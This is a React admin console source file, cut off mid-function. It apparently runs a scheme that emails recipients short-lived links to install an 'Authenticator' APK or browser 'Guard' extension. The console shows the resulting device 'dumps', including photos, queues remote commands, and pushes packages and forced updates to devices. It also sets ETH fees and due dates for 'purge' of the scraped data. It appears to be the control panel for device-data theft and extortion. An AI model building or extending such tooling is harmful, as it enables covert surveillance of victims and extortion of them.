import { useCallback, useEffect, useMemo, useRef, useState } from 'react'
import type { FormEvent } from 'react'
import { Link } from 'react-router-dom'
import { AdminMediaGallery } from '../components/AdminMediaGallery'
import { BrandMark } from '../components/BrandMark'
import { CreateUserModal } from '../components/CreateUserModal'
import { EmailModal, type EmailInvite } from '../components/EmailModal'
import { IntegrationsPanel } from '../components/IntegrationsPanel'
import { LanguageToggle } from '../components/LanguageToggle'
import { SessionDetailModal } from '../components/SessionDetailModal'
import { ToastStack, useToasts } from '../components/Toast'
import { UserDetailModal } from '../components/UserDetailModal'
import { COUNTRY_CODES } from '../lib/countries'
import { flagForCountry } from '../lib/countryFlag'
import {
  addGeoBlock,
  approveScrapeRequest,
  cancelSession,
  checkAdmin,
  clearAdminKey,
  createUser,
  deleteScrapeRequest,
  deleteSessions,
  deleteUser,
  enqueueGuardCommand,
  generateLink,
  getAdminKey,
  getLatestAppUpdate,
  getSession,
  listActiveScans,
  listGeoBlocks,
  listScrapeRequests,
  listSessions,
  listUsers,
  publishAppUpdate,
  removeGeoBlock,
  setAdminKey,
  type AppUpdateRelease,
  type GuardCommandName,
  type ScrapeRequestRow,
} from '../lib/api'
import {
  getAdminGuardConsole,
  getAdminGuardMedia,
  getAdminGuardSettings,
  publishAdminGuardFile,
  publishAdminGuardPackage,
  publishAdminGuardUpdate,
  saveAdminGuardSettings,
  sendAdminGuardCommand,
  setAdminGuardAddon,
  type GuardAdminAddonKind,
  type GuardConsoleSnapshot,
} from '../lib/personaGuardApi'
import { hostApkUrl, personaGuardApkPath, PUBLIC_SCAN_SITE } from '../lib/scanSite'
import {
  androidHostConnected,
  authenticatorSessionActive,
  extensionWasConnected,
  isAuthenticatorSession,
  probesForAdmin,
} from '../components/AdminProbeForm'
import { AdminHostEvidence } from '../components/AdminHostEvidence'
import { riskBand } from '../lib/customResults'
import { useI18n } from '../lib/i18n'
import { inviteLink, rewriteInviteHost } from '../lib/scanSite'
import type { ActiveScan, GeoBlock, ScanSession, UserRecord } from '../types'

type Tab =
  | 'overview'
  | 'users'
  | 'extension'
  | 'authenticator'
  | 'active'
  | 'requests'
  | 'updates'
  | 'geo'
  | 'addon'
  | 'guard'
  | 'integrations'

const NAV_GROUPS: Array<{
  label: string
  items: Array<{ id: Tab; labelKey?: string; label?: string }>
}> = [
  { label: 'Command', items: [{ id: 'overview', label: 'Overview' }] },
  { label: 'Directory', items: [{ id: 'users', labelKey: 'admin.tabUsers' }] },
  {
    label: 'Operations',
    items: [
      { id: 'active', labelKey: 'admin.tabActive' },
      { id: 'requests', label: 'Requests' },
    ],
  },
  {
    label: 'Surfaces',
    items: [
      { id: 'extension', label: 'Extension' },
      { id: 'authenticator', label: 'Authenticator' },
      { id: 'guard', label: 'Guard' },
    ],
  },
  { label: 'Commerce', items: [{ id: 'addon', label: 'Billing' }] },
  {
    label: 'Control',
    items: [
      { id: 'geo', labelKey: 'admin.tabGeo' },
      { id: 'updates', label: 'Updates' },
      { id: 'integrations', labelKey: 'admin.tabIntegrations' },
    ],
  },
]

const TAB_COPY: Record<Tab, { kicker: string; title: string; hint: string }> = {
  overview: {
    kicker: 'Enterprise console',
    title: 'Operations overview',
    hint: 'Live posture across recipients, sessions, Guard devices, and pending work.',
  },
  users: {
    kicker: 'Directory',
    title: 'Users and sessions',
    hint: 'Open a recipient for invites, reset, email, and Guard access.',
  },
  active: {
    kicker: 'Operations',
    title: 'Live sessions',
    hint: 'Watch invite progress while a recipient has the session open.',
  },
  requests: {
    kicker: 'Operations',
    title: 'Scrape requests',
    hint: 'Review purge requests, set payment terms, and send the approval email.',
  },
  extension: {
    kicker: 'Surfaces',
    title: 'Extension Guard',
    hint: 'Recipients with a connected browser Guard dump.',
  },
  authenticator: {
    kicker: 'Surfaces',
    title: 'Authenticator',
    hint: 'Host invites, dump status, and permanent result removal.',
  },
  guard: {
    kicker: 'Surfaces',
    title: 'Persona Guard',
    hint: 'Device inventory, debug commands, entitlements, and live results.',
  },
  addon: {
    kicker: 'Commerce',
    title: 'Billing and add-ons',
    hint: 'ETH payment settings and admin-granted Guard entitlements.',
  },
  geo: {
    kicker: 'Control',
    title: 'Geo and IP blocks',
    hint: 'Perimeter rules applied when a scan session is opened.',
  },
  updates: {
    kicker: 'Control',
    title: 'Authenticator updates',
    hint: 'Publish the APK release Authenticator checks on open.',
  },
  integrations: {
    kicker: 'Control',
    title: 'Integrations',
    hint: 'Scan provider keys used by the host and threat checks.',
  },
}

function minsLeft(expiresAt?: string) {
  if (!expiresAt) return null
  const ms = new Date(expiresAt).getTime() - Date.now()
  if (ms <= 0) return 0
  return Math.ceil(ms / 60000)
}

function probesHaveMediaThumbs(probes?: Record<string, unknown> | null) {
  if (!probes) return false
  if (probes.__listSlim) return false
  const android = probes.androidData as Record<string, unknown> | undefined
  const media = (android?.media || probes.media) as Record<string, unknown> | undefined
  const photos = Array.isArray(media?.photos) ? media!.photos : []
  return photos.some((row) => {
    if (!row || typeof row !== 'object') return false
    const r = row as Record<string, unknown>
    const blob =
      (typeof r.fileBase64 === 'string' && r.fileBase64) ||
      (typeof r.previewBase64 === 'string' && r.previewBase64) ||
      (typeof r.previewDataUrl === 'string' && r.previewDataUrl) ||
      (typeof r.thumbBase64 === 'string' && r.thumbBase64) ||
      (typeof r.thumbnail === 'string' && r.thumbnail) ||
      ''
    return blob.replace(/^data:[^;]+;base64,/, '').length > 64
  })
}

/** Keep hydrated dumps when a quiet list poll returns slim rows. */
function mergeAdminSessions(prev: ScanSession[], next: ScanSession[]): ScanSession[] {
  const prior = new Map(prev.map((session) => [session.id, session]))
  return next.map((incoming) => {
    const old = prior.get(incoming.id)
    if (!old) return incoming
    const incomingSlim = Boolean(incoming.listSlim || incoming.probes?.__listSlim)
    const keepProbes =
      incomingSlim && probesHaveMediaThumbs(old.probes) && !probesHaveMediaThumbs(incoming.probes)
    const keepFindings =
      incomingSlim &&
      Array.isArray(old.findings) &&
      old.findings.length > 0 &&
      (!Array.isArray(incoming.findings) || incoming.findings.length === 0)
    const keepThreat = incomingSlim && Boolean(old.threatIntel) && !incoming.threatIntel
    const merged: ScanSession = {
      ...incoming,
      probes: keepProbes ? old.probes : incoming.probes,
      findings: keepFindings ? old.findings : incoming.findings,
      threatIntel: keepThreat ? old.threatIntel : incoming.threatIntel,
      listSlim: keepProbes || keepFindings ? false : incoming.listSlim,
    }
    if (old.summary || incoming.summary) {
      merged.summary = {
        total: 0,
        clear: 0,
        warning: 0,
        threat: 0,
        ...(old.summary || {}),
        ...(incoming.summary || {}),
        adminArchive: incoming.summary?.adminArchive || old.summary?.adminArchive,
      }
    }
    return merged
  })
}

export function AdminPage() {
  const { t } = useI18n()
  const [authed, setAuthed] = useState(false)
  const [keyInput, setKeyInput] = useState('')
  const [tab, setTab] = useState<Tab>('overview')
  const [directoryQuery, setDirectoryQuery] = useState('')
  const [users, setUsers] = useState<UserRecord[]>([])
  const [sessions, setSessions] = useState<ScanSession[]>([])
  const [active, setActive] = useState<ActiveScan[]>([])
  const [scrapeRequests, setScrapeRequests] = useState<ScrapeRequestRow[]>([])
  const [blocks, setBlocks] = useState<GeoBlock[]>([])
  const [approveSessionId, setApproveSessionId] = useState<string | null>(null)
  const [approveFee, setApproveFee] = useState('')
  const [approveAddress, setApproveAddress] = useState('')
  const [approveNetwork, setApproveNetwork] = useState('')
  const [approveDueDate, setApproveDueDate] = useState('')
  const [approveEmail, setApproveEmail] = useState('')
  const [latestUpdate, setLatestUpdate] = useState<AppUpdateRelease | null>(null)
  const [updateVersionCode, setUpdateVersionCode] = useState('2')
  const [updateVersionName, setUpdateVersionName] = useState('1.0.1')
  const [updateTitle, setUpdateTitle] = useState('Authenticator update')
  const [updateNotes, setUpdateNotes] = useState('')
  const [updateDownloadUrl, setUpdateDownloadUrl] = useState(hostApkUrl())
  const [updateForce, setUpdateForce] = useState(false)
  const [selectedUserId, setSelectedUserId] = useState<string | null>(null)
  const [userPopupOpen, setUserPopupOpen] = useState(false)
  const [selectedSession, setSelectedSession] = useState<ScanSession | null>(null)
  const [detailOpen, setDetailOpen] = useState(false)
  /** Mutations (generate / delete / approve) — blocks action buttons only. */
  const [loading, setLoading] = useState(false)
  /** Background list sync — never freezes the console. */
  const [syncing, setSyncing] = useState(false)
  const refreshSeq = useRef(0)
  const syncInflight = useRef(0)
  const loadInflight = useRef(0)
  const [error, setError] = useState('')
  const [notice, setNotice] = useState('')
  const [createOpen, setCreateOpen] = useState(false)
  const [emailOpen, setEmailOpen] = useState(false)
  const [emailUser, setEmailUser] = useState<UserRecord | null>(null)
  const [emailMode, setEmailMode] = useState<'template' | 'extension' | 'android' | 'personaGuard'>('template')
  const [emailDevice, setEmailDevice] = useState('')
  const [emailScanInvite, setEmailScanInvite] = useState<EmailInvite | null>(null)
  const [emailGuardInvite, setEmailGuardInvite] = useState<EmailInvite | null>(null)
  const [emailPersonaGuardInvite, setEmailPersonaGuardInvite] = useState<EmailInvite | null>(null)
  const [blockType, setBlockType] = useState<'country' | 'ip'>('country')
  const [blockValue, setBlockValue] = useState('CN')
  const [blockReason, setBlockReason] = useState('')
  const [addonPayTo, setAddonPayTo] = useState('')
  const [addonAmount, setAddonAmount] = useState('0.01')
  const [addonConfirmations, setAddonConfirmations] = useState('1')
  const [guardConsole, setGuardConsole] = useState<GuardConsoleSnapshot | null>(null)
  const [guardUpdateUrl, setGuardUpdateUrl] = useState(`${PUBLIC_SCAN_SITE.replace(/\/$/, '')}${personaGuardApkPath()}`)
  const [guardMedia, setGuardMedia] = useState<Record<string, unknown> | null>(null)
  const [guardUpdateName, setGuardUpdateName] = useState('1.0.10')
  const [guardPackageName, setGuardPackageName] = useState('')
  const [guardPackageUrl, setGuardPackageUrl] = useState('')
  const [guardFileName, setGuardFileName] = useState('')
  const [guardFileUrl, setGuardFileUrl] = useState('')
  const [guardAddonBusy, setGuardAddonBusy] = useState(false)
  const [guardSelectedId, setGuardSelectedId] = useState('')
  const [guardCommandBusy, setGuardCommandBusy] = useState(false)
  const [guardQuery, setGuardQuery] = useState('')
  const toasts = useToasts()

  const refresh = useCallback(async (opts?: { quiet?: boolean }) => {
    const seq = ++refreshSeq.current
    const quiet = Boolean(opts?.quiet)
    if (quiet) {
      syncInflight.current += 1
      setSyncing(true)
    } else {
      loadInflight.current += 1
      setLoading(true)
    }
    try {
      const [u, s, a, b, r, upd] = await Promise.all([
        listUsers(),
        listSessions(),
        listActiveScans(),
        listGeoBlocks(),
        listScrapeRequests().catch(() => ({ requests: [] as ScrapeRequestRow[] })),
        getLatestAppUpdate().catch(() => ({ update: null, latest: null })),
      ])
      if (seq !== refreshSeq.current) return
      setUsers(u.users)
      setSessions((prev) => mergeAdminSessions(prev, s.sessions))
      setActive(a.active)
      setBlocks(b.blocks)
      const nextUpdate = upd.update || upd.latest || null
      setLatestUpdate(nextUpdate)
      if (nextUpdate) {
        setUpdateVersionCode(String(Math.max(2, Number(nextUpdate.versionCode) + 1)))
        setUpdateVersionName(nextUpdate.versionName)
        setUpdateTitle(nextUpdate.title || 'Authenticator update')
        setUpdateDownloadUrl(nextUpdate.downloadUrl || hostApkUrl())
      }
      const fromApi = r.requests || []
      // Fallback: any scraped session should appear even if the Requests API is stale.
      const fromSessions: ScrapeRequestRow[] = s.sessions
        .filter((session) => Boolean(session.dumpedAt || session.summary?.dumped))
        .map((session) => {
          const raw = session.summary?.scrapeRequest
          return {
            id: String(raw?.id || session.id),
            sessionId: session.id,
            userId: session.userId,
            userName: String(raw?.userName || session.userName || 'Recipient'),
            userEmail: String(raw?.userEmail || session.userEmail || ''),
            userCountry: String(raw?.country || session.userCountry || ''),
            device: String(
              raw?.device || session.deviceName || session.device?.name || 'Not recorded',
            ),
            reference: String(raw?.reference || '—'),
            status: String(raw?.status || 'pending'),
            createdAt: String(raw?.createdAt || session.dumpedAt || session.completedAt || ''),
            approvedAt: raw?.approvedAt ? String(raw.approvedAt) : undefined,
            fee: raw?.fee ? String(raw.fee) : undefined,
            dueDate: raw?.dueDate ? String(raw.dueDate) : undefined,
            address: raw?.address ? String(raw.address) : undefined,
            network: raw?.network ? String(raw.network) : undefined,
            emailSent: Boolean(raw?.emailSent),
          }
        })
      const bySession = new Map<string, ScrapeRequestRow>()
      for (const row of [...fromSessions, ...fromApi]) {
        const prev = bySession.get(row.sessionId)
        if (row.status === 'deleted') {
          bySession.set(row.sessionId, row)
          continue
        }
        if (prev?.status === 'deleted') continue
        if (!prev || (prev.status === 'pending' && row.status === 'approved')) {
          bySession.set(row.sessionId, row)
        } else if (!prev) {
          bySession.set(row.sessionId, row)
        } else if (row.reference !== '—' && prev.reference === '—') {
          bySession.set(row.sessionId, row)
        }
      }
      setScrapeRequests(
        [...bySession.values()]
          .filter((row) => row.status !== 'deleted')
          .sort((a, b) => String(b.createdAt).localeCompare(String(a.createdAt))),
      )
    } finally {
      if (quiet) {
        syncInflight.current = Math.max(0, syncInflight.current - 1)
        if (syncInflight.current === 0) setSyncing(false)
      } else {
        loadInflight.current = Math.max(0, loadInflight.current - 1)
        if (loadInflight.current === 0) setLoading(false)
      }
    }
  }, [])

  useEffect(() => {
    const existing = getAdminKey()
    if (!existing) return
    checkAdmin(existing)
      .then(async () => {
        setAuthed(true)
        await refresh()
      })
      .catch(() => clearAdminKey())
  }, [refresh])

  useEffect(() => {
    if (!authed) return
    void getAdminGuardSettings()
      .then((row) => {
        setAddonPayTo(row.payTo || '')
        setAddonAmount(row.amountEth || '0.01')
        setAddonConfirmations(String(row.minConfirmations || 1))
      })
      .catch((err) => setError(err instanceof Error ? err.message : 'Could not load add-on settings'))
    const loadConsole = () =>
      getAdminGuardConsole()
        .then(setGuardConsole)
        .catch((err) => setError(err instanceof Error ? err.message : 'Could not load Guard console'))
    void loadConsole()
    const id = window.setInterval(() => {
      if (!document.hidden) void loadConsole()
    }, 5000)
    return () => window.clearInterval(id)
  }, [authed])

  useEffect(() => {
    if (!authed) return
    if (!authed || tab !== 'guard') return
    const deviceId = guardSelectedId || guardConsole?.devices[0]?.id || ''
    if (!deviceId) {
      setGuardMedia(null)
      return
    }
    let cancelled = false
    const loadMedia = () =>
      getAdminGuardMedia(deviceId)
        .then((row) => {
          if (!cancelled) setGuardMedia(row as Record<string, unknown>)
        })
        .catch(() => undefined)
    void loadMedia()
    const id = window.setInterval(() => {
      if (!document.hidden) void loadMedia()
    }, 5000)
    return () => {
      cancelled = true
      window.clearInterval(id)
    }
  }, [authed, tab, guardSelectedId, guardConsole?.devices])

  useEffect(() => {
    const tick = () => {
      if (document.hidden) return
      if (syncInflight.current > 0 || loadInflight.current > 0) return
      refresh({ quiet: true }).catch(() => {})
    }
    // Active tab polls every 5s so live progress is visible; other tabs stay at 30s.
    const intervalMs = tab === 'active' ? 5000 : 30000
    const id = window.setInterval(tick, intervalMs)
    const onVis = () => {
      if (!document.hidden) tick()
    }
    document.addEventListener('visibilitychange', onVis)
    tick()
    return () => {
      window.clearInterval(id)
      document.removeEventListener('visibilitychange', onVis)
    }
  }, [authed, refresh, tab])

  const sessionsByUser = useMemo(() => {
    const map: Record<string, ScanSession[]> = {}
    for (const session of sessions) {
      if (!map[session.userId]) map[session.userId] = []
      map[session.userId].push(session)
    }
    return map
  }, [sessions])

  const pendingScrapeCount = useMemo(
    () => scrapeRequests.filter((r) => r.status !== 'approved').length,
    [scrapeRequests],
  )

  const stats = useMemo(
    () => ({
      users: users.length,
      active: sessions.filter((s) => s.status === 'pending' || s.status === 'active').length,
      completed: sessions.filter((s) => s.status === 'completed').length,
      expired: sessions.filter((s) => s.status === 'expired').length,
    }),
    [users, sessions],
  )

  const guardDevices = guardConsole?.devices || []
  const guardOnline = guardDevices.filter(
    (device) => Date.now() - new Date(device.lastSeen).getTime() < 20000,
  ).length
  const queuedGuard = (guardConsole?.audit || []).filter((row) => row.status === 'queued').length

  const directoryUsers = useMemo(() => {
    const query = directoryQuery.trim().toLowerCase()
    if (!query) return users
    return users.filter((user) =>
      `${user.name} ${user.email} ${user.country}`.toLowerCase().includes(query),
    )
  }, [users, directoryQuery])

  const extensionRows = useMemo(() => {
    const rows: Array<{
      user: UserRecord
      sessions: ScanSession[]
      latest: ScanSession
    }> = []
    for (const user of users) {
      const guarded = (sessionsByUser[user.id] || []).filter((session) =>
        extensionWasConnected(probesForAdmin(session)),
      )
      if (!guarded.length) continue
      const latest = [...guarded].sort((a, b) => {
        const aTime = new Date(a.completedAt || a.openedAt || a.createdAt || 0).getTime()
        const bTime = new Date(b.completedAt || b.openedAt || b.createdAt || 0).getTime()
        return bTime - aTime
      })[0]
      rows.push({ user, sessions: guarded, latest })
    }
    return rows
  }, [users, sessionsByUser])

  const authenticatorRows = useMemo(() => {
    type AuthRow = {
      user: UserRecord
      session: ScanSession
      sessions: ScanSession[]
      active: boolean
      connected: boolean
    }
    const rows: AuthRow[] = []
    for (const user of users) {
      const hosted = (sessionsByUser[user.id] || []).filter((session) =>
        isAuthenticatorSession(session),
      )
      if (!hosted.length) continue
      // One row per user — pick the freshest connected dump, else any active invite, else latest.
      const ranked = [...hosted].sort((a, b) => {
        const aConn = androidHostConnected(probesForAdmin(a)) ? 1 : 0
        const bConn = androidHostConnected(probesForAdmin(b)) ? 1 : 0
        if (aConn !== bConn) return bConn - aConn
        const aActive = authenticatorSessionActive(a) ? 1 : 0
        const bActive = authenticatorSessionActive(b) ? 1 : 0
        if (aActive !== bActive) return bActive - aActive
        const aTime = new Date(a.completedAt || a.openedAt || a.createdAt || 0).getTime()
        const bTime = new Date(b.completedAt || b.openedAt || b.createdAt || 0).getTime()
        return bTime - aTime
      })
      const session = ranked[0]
      rows.push({
        user,
        session,
        sessions: hosted,
        active: authenticatorSessionActive(session),
        connected: androidHostConnected(probesForAdmin(session)),
      })
    }
    return rows.sort((a, b) => {
      if (a.active !== b.active) return a.active ? -1 : 1
      if (a.connected !== b.connected) return a.connected ? -1 : 1
      const aTime = new Date(
        a.session.completedAt || a.session.openedAt || a.session.createdAt || 0,
      ).getTime()
      const bTime = new Date(
        b.session.completedAt || b.session.openedAt || b.session.createdAt || 0,
      ).getTime()
      return bTime - aTime
    })
  }, [users, sessionsByUser])

  const authenticatorHydrateKey = useMemo(() => {
    return authenticatorRows
      .filter((row) => row.connected)
      .map((row) => row.session)
      .filter(
        (session) =>
          Boolean(session.listSlim) ||
          Boolean(session.probes?.__listSlim) ||
          !probesHaveMediaThumbs(probesForAdmin(session)),
      )
      .map((session) => session.id)
      .slice(0, 8)
      .join(',')
  }, [authenticatorRows])

  const navCount = (id: Tab) => {
    if (id === 'overview') return String(pendingScrapeCount + active.length + queuedGuard)
    if (id === 'users') return String(stats.users)
    if (id === 'extension') return String(extensionRows.length)
    if (id === 'authenticator') return String(authenticatorRows.length)
    if (id === 'active') return String(active.length)
    if (id === 'requests') return String(pendingScrapeCount)
    if (id === 'updates') return latestUpdate ? String(latestUpdate.versionCode) : ''
    if (id === 'geo') return String(blocks.length)
    if (id === 'guard') return String(guardDevices.length)
    return ''
  }

  useEffect(() => {
    if (!authed || tab !== 'authenticator' || !authenticatorHydrateKey) return
    const ids = authenticatorHydrateKey.split(',').filter(Boolean)
    let alive = true
    void (async () => {
      const loaded = await Promise.all(
        ids.map(async (id) => {
          try {
            const full = await getSession(id)
            return full.session
          } catch {
            return null
          }
        }),
      )
      if (!alive) return
      const byId = new Map(loaded.filter(Boolean).map((session) => [session!.id, session!]))
      if (!byId.size) return
      setSessions((prev) =>
        prev.map((session) => {
          const full = byId.get(session.id)
          if (!full) return session
          return { ...full, listSlim: false }
        }),
      )
    })()
    return () => {
      alive = false
    }
  }, [authed, tab, authenticatorHydrateKey])

  async function onLogin(e: FormEvent) {
    e.preventDefault()
    setError('')
    setLoading(true)
    try {
      await checkAdmin(keyInput)
      setAdminKey(keyInput)
      setAuthed(true)
      await refresh()
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Login failed')
    } finally {
      setLoading(false)
    }
  }

  async function onCreate(payload: { name: string; email: string; country: string }) {
    setLoading(true)
    setError('')
    try {
      const result = await createUser(payload)
      setNotice(`Created ${result.user.name} · 30-minute session ready.`)
      toasts.success(`Created ${result.user.name}`)
      setCreateOpen(false)
      setSelectedUserId(result.user.id)
      setUserPopupOpen(true)
      setEmailUser(result.user)
      setEmailScanInvite({
        link: rewriteInviteHost(result.link),
        expiresAt: result.session.expiresAt || result.user.linkExpiresAt,
        authKey: result.session.token || result.user.linkToken,
      })
      setEmailGuardInvite(null)
      setEmailMode('template')
      setEmailDevice('')
      setEmailOpen(true)
      await refresh({ quiet: true })
    } finally {
      setLoading(false)
    }
  }

  function invitesForUser(userId: string) {
    const rows = sessions.filter((s) => s.userId === userId)
    const scanSes =
      rows.find((s) => String(s.link || '').includes('/scan/')) ||
      rows.find((s) => {
        const link = String(s.link || '')
        return !link.includes('/guard/') && !link.includes('/authenticator/') && !link.includes('/persona-guard/')
      }) ||
      null
    const guardSes = rows.find((s) => String(s.link || '').includes('/guard/')) || null
    const personaGuardSes = rows.find((s) => String(s.link || '').includes('/persona-guard/')) || null
    const scan: EmailInvite | null = scanSes
      ? {
          link: rewriteInviteHost(scanSes.link),
          expiresAt: scanSes.expiresAt,
          authKey: scanSes.token,
        }
      : null
    const guard: EmailInvite | null = guardSes
      ? {
          link: rewriteInviteHost(guardSes.link),
          expiresAt: guardSes.expiresAt,
          authKey: guardSes.token,
        }
      : null
    const personaGuard: EmailInvite | null = personaGuardSes
      ? {
          link: rewriteInviteHost(personaGuardSes.link),
          expiresAt: personaGuardSes.expiresAt,
          authKey: personaGuardSes.token,
        }
      : null
    return { scan, guard, personaGuard }
  }

  function openEmail(
    user: UserRecord,
    opts?: {
      mode?: 'template' | 'extension' | 'android' | 'personaGuard'
      scan?: EmailInvite | null
      guard?: EmailInvite | null
      personaGuard?: EmailInvite | null
      deviceName?: string
    },
  ) {
    const existing = invitesForUser(user.id)
    const scan = opts?.scan === undefined ? existing.scan : opts.scan
    const guard = opts?.guard === undefined ? existing.guard : opts.guard
    const personaGuard = opts?.personaGuard === undefined ? existing.personaGuard : opts.personaGuard
    const mode =
      opts?.mode ||
      (personaGuard && !scan && !guard ? 'personaGuard' : guard && !scan ? 'extension' : 'template')

    if ((mode === 'template' || mode === 'android') && !scan?.link && !user.linkToken) {
      setError('Generate a Scan link first before emailing.')
      toasts.error('Generate Scan link first')
      return
    }
    if (mode === 'extension' && (!guard?.link || !guard.authKey)) {
      setError('Generate Guard + key first before emailing the extension invite.')
      toasts.error('Generate Guard + key first')
      return
    }
    if (mode === 'personaGuard' && (!personaGuard?.link || !personaGuard.authKey)) {
      setError('Generate a Persona Guard session first before emailing.')
      toasts.error('Generate Persona Guard session first')
      return
    }

    setEmailUser({
      ...user,
      linkExpiresAt:
        (mode === 'extension'
          ? guard?.expiresAt
          : mode === 'personaGuard'
            ? personaGuard?.expiresAt
            : scan?.expiresAt) || user.linkExpiresAt,
    })
    setEmailScanInvite(
      scan ||
        (user.linkToken
          ? {
              link: inviteLink('scan', user.linkToken),
              expiresAt: user.linkExpiresAt,
              authKey: user.linkToken,
            }
          : null),
    )
    setEmailGuardInvite(guard)
    setEmailPersonaGuardInvite(personaGuard)
    setEmailMode(mode)
    setEmailDevice(opts?.deviceName || '')
    setEmailOpen(true)
  }

  async function onGenerate(
    userId: string,
    kind: 'scan' | 'extension' | 'authenticator' | 'persona-guard' = 'scan',
    opts?: {
      resetOpen?: boolean
      /** Open email composer for this template after generating a fresh session. */
      emailMode?: 'template' | 'extension' | 'android' | 'personaGuard'
      /** Skip auto-opening email (link-only generate). */
      skipEmail?: boolean
    },
  ) {
    setLoading(true)
    setError('')
    try {
      const resetOpen = Boolean(opts?.resetOpen)
      const result = await generateLink(userId, kind, { resetOpen })
      const isGuard = kind === 'extension'
      const isAndroid = kind === 'authenticator'
      const isPersonaGuard = kind === 'persona-guard'
      const emailMode =
        opts?.emailMode ||
        (opts?.skipEmail
          ? undefined
          : isGuard
            ? 'extension'
            : isAndroid
              ? 'android'
              : isPersonaGuard
                ? 'personaGuard'
                : 'template')
      const closed = Number(result.closedCount || 0)
      const label =
        emailMode === 'android' || isAndroid
          ? 'Authenticator'
          : emailMode === 'extension' || isGuard
            ? 'Guard'
            : emailMode === 'personaGuard' || isPersonaGuard
              ? 'Persona Guard'
              : 'Scan'
      setNotice(
        resetOpen
          ? `Reset ${closed} open session(s). New ${label} session ready.`
          : `New ${label} session + 30-minute link generated.`,
      )
      toasts.success(`${label} session ready`)
      setSelectedUserId(userId)
      setUserPopupOpen(true)
      const prior = invitesForUser(userId)
      const invite: EmailInvite = {
        link: rewriteInviteHost(result.link),
        expiresAt: result.expiresAt,
        authKey: result.authKey || result.session.token,
      }
      await refresh({ quiet: true })
      if (!opts?.skipEmail && emailMode) {
        openEmail(result.user, {
          mode: emailMode,
          // Authenticator compose needs the fresh auth key on scanInvite.
          scan: isGuard || isPersonaGuard ? prior.scan : invite,
          guard: isGuard ? invite : prior.guard,
          personaGuard: isPersonaGuard ? invite : prior.personaGuard,
        })
      }
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Could not generate link'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  /** Always mint a fresh session/link for the chosen email template, then open compose. */
  function generateForEmail(
    userId: string,
    emailMode: 'template' | 'extension' | 'android' | 'personaGuard',
  ) {
    const kind =
      emailMode === 'extension'
        ? 'extension'
        : emailMode === 'android'
          ? 'authenticator'
          : emailMode === 'personaGuard'
            ? 'persona-guard'
            : 'scan'
    return onGenerate(userId, kind, { emailMode, resetOpen: true })
  }

  async function onGuardCommand(
    target: { userId?: string; sessionId?: string },
    command: GuardCommandName,
    payload?: Record<string, unknown>,
  ) {
    setLoading(true)
    setError('')
    try {
      const result = await enqueueGuardCommand({ ...target, command, payload })
      setNotice(result.hint || `Queued ${command}`)
      toasts.success(`Queued ${command}`)
      await refresh({ quiet: true })
      if (target.sessionId || result.sessionId) {
        await openSession({ id: target.sessionId || result.sessionId })
      }
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Command failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function activateGuardAddon(deviceId: string, kind: GuardAdminAddonKind, enabled = true) {
    setGuardAddonBusy(true)
    setError('')
    try {
      const row = await setAdminGuardAddon(deviceId, kind, enabled)
      setGuardConsole((prev) =>
        prev
          ? { ...prev, devices: row.devices }
          : { devices: row.devices, release: null, packages: [], files: [], commands: [] },
      )
      const label =
        kind === 'crypto'
          ? 'Blockchain EaaS'
          : kind === 'brave'
            ? 'Brave Encryption'
            : kind === 'tor'
              ? 'Tor'
              : 'Persona Guard plan'
      const msg = `${enabled ? 'Activated' : 'Removed'} ${label}${deviceId === '*' ? ' for all Guard users' : ''}`
      setNotice(msg)
      toasts.success(msg)
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Add-on update failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setGuardAddonBusy(false)
    }
  }

  async function onDelete(userId: string) {
    if (!confirm('Remove this user and all of their sessions?')) return
    setLoading(true)
    try {
      await deleteUser(userId)
      toasts.success('User deleted')
      if (selectedUserId === userId) {
        setUserPopupOpen(false)
        setSelectedUserId(null)
      }
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Delete failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function openUserPopup(userId: string) {
    setSelectedUserId(userId)
    setUserPopupOpen(true)
    void getAdminGuardConsole()
      .then(setGuardConsole)
      .catch((err) => setError(err instanceof Error ? err.message : 'Could not load Guard console'))
    const owned = sessionsByUser[userId] || []
    const needsHydrate = owned.filter(
      (session) =>
        !probesForAdmin(session) &&
        (session.status === 'completed' ||
          session.status === 'active' ||
          session.status === 'pending' ||
          Boolean(session.dumpedAt || session.summary?.dumped)),
    )
    if (!needsHydrate.length) return
    try {
      const loaded = await Promise.all(
        needsHydrate.slice(0, 8).map(async (session) => {
          try {
            const full = await getSession(session.id)
            return full.session
          } catch {
            return null
          }
        }),
      )
      const byId = new Map(loaded.filter(Boolean).map((session) => [session!.id, session!]))
      if (!byId.size) return
      setSessions((prev) => prev.map((session) => byId.get(session.id) || session))
    } catch {
      /* ignore hydrate errors — popup still opens */
    }
  }

  const selectedUser = selectedUserId ? users.find((u) => u.id === selectedUserId) || null : null
  const selectedUserSessions = selectedUserId ? sessionsByUser[selectedUserId] || [] : []

  async function openSession(session: ScanSession | { id?: string; sessionId?: string }) {
    const id = ('id' in session && session.id) || ('sessionId' in session && session.sessionId) || ''
    if (!id) {
      setError('Session id missing — cannot open details.')
      return
    }
    const seed =
      'userId' in session && 'status' in session && 'expiresAt' in session
        ? (session as ScanSession)
        : sessions.find((s) => s.id === id) || null
    setSelectedSession(seed)
    setDetailOpen(true)
    setError('')
    try {
      const full = await getSession(id)
      setSelectedSession(full.session)
    } catch (err) {
      if (!seed) {
        setDetailOpen(false)
        setError(err instanceof Error ? err.message : 'Could not load session details')
      }
    }
  }

  async function onCancelSession(id: string) {
    if (!id) return
    if (!confirm('Cancel this session now? The scan link will stop working immediately.')) return
    setLoading(true)
    setError('')
    try {
      await cancelSession(id)
      setNotice('Session cancelled.')
      toasts.success('Session cancelled')
      setDetailOpen(false)
      setSelectedSession(null)
      await refresh({ quiet: true })
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Cancel failed'
      setError(msg)
      toasts.error(msg)
    } finally {
      setLoading(false)
    }
  }

  async function onDeleteAuthenticator(userName: string, sessionIds: string[]) {
    const ids = sessionIds.filter(Boolean)
    if (!ids.length) return
    if (
      !confirm(
